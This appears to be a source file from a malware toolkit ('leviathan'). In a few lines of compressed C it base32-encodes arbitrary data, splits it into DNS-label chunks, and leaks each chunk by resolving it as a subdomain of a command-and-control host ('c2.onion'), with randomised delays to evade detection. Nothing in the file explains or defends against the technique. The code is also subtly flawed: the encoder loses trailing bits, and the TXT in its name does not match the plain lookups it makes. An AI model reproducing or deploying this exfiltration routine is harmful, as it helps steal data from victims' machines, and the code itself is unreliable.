#include "../include/leviathan.h"
static void b32e(u8*d,u32 l,char*o){static const char t[]="abcdefghijklmnopqrstuvwxyz234567";u32 p=0;for(u32 i=0;i<l;i+=5){u64 v=0;int b=0;for(u32 j=0;j<5&&(i+j)<l;j++){v=(v<<8)|d[i+j];b+=8;}while(b>=5){o[p++]=t[(v>>(b-5))&0x1F];b-=5;}}o[p]=0;}
void lv_stego_dns_txt(u8*d,u32 l){char e[256];b32e(d,l,e);u32 cs=63;u32 c=(strlen(e)+cs-1)/cs;for(u32 i=0;i<c;i++){char ch[64];u32 s=i*cs;u32 cl=strlen(e+s);cl=cl<cs?cl:cs;memcpy(ch,e+s,cl);ch[cl]=0;char dm[256];snprintf(dm,256,"%s.c2.onion",ch);gethostbyname(dm);Sleep(50+rand()%200);}}
